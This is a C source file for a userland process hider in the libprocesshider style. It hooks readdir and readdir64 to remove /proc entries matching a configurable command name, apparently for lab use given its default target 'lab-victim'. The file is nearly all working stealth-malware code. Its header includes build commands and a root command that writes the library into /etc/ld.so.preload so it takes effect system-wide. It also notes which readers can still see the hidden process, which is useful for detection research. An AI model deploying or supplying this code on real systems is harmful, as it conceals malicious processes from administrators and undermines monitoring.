/* hide.c: userland process hider, the libprocesshider pattern.
 *
 * Hooks readdir/readdir64 and drops every /proc entry whose comm equals
 * $HIDE_COMM (default "lab-victim"). Nothing else is touched: a reader
 * that stats /proc/<pid> by path, or that does not go through libc at all
 * (a static binary, Go without cgo), sees the process as usual.
 *
 *   gcc -shared -fPIC -O2 -o hide.so hide.c
 *   LD_PRELOAD=./hide.so ps -C lab-victim        # per process
 *   echo /tmp/czt-lab/hide.so > /etc/ld.so.preload  # every dynamic process (root)
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <dlfcn.h>
#include <fcntl.h>
#include <limits.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

static const char *target(void) {
	const char *t = getenv("HIDE_COMM");
	return t ? t : "lab-victim";
}

/* Only filter the top-level /proc listing. */
static int is_proc(DIR *d) {
	char link[32], path[PATH_MAX];
	snprintf(link, sizeof link, "/proc/self/fd/%d", dirfd(d));
	ssize_t n = readlink(link, path, sizeof path - 1);
	if (n < 0)
		return 0;
	path[n] = 0;
	return strcmp(path, "/proc") == 0;
}

static int hidden(const char *name) {
	char path[64], comm[64];
	if (name[0] < '0' || name[0] > '9')
		return 0;
	snprintf(path, sizeof path, "/proc/%s/comm", name);
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return 0;
	ssize_t n = read(fd, comm, sizeof comm - 1);
	close(fd);
	if (n <= 0)
		return 0;
	comm[n] = 0;
	char *nl = strchr(comm, '\n');
	if (nl)
		*nl = 0;
	return strcmp(comm, target()) == 0;
}

#define HOOK(fn, T)                                              \
	T *fn(DIR *d) {                                              \
		static T *(*real)(DIR *);                                \
		if (!real)                                               \
			real = dlsym(RTLD_NEXT, #fn);                        \
		int proc = is_proc(d);                                   \
		T *e;                                                    \
		while ((e = real(d)) && proc && hidden(e->d_name))       \
			;                                                    \
		return e;                                                \
	}

HOOK(readdir, struct dirent)
HOOK(readdir64, struct dirent64)
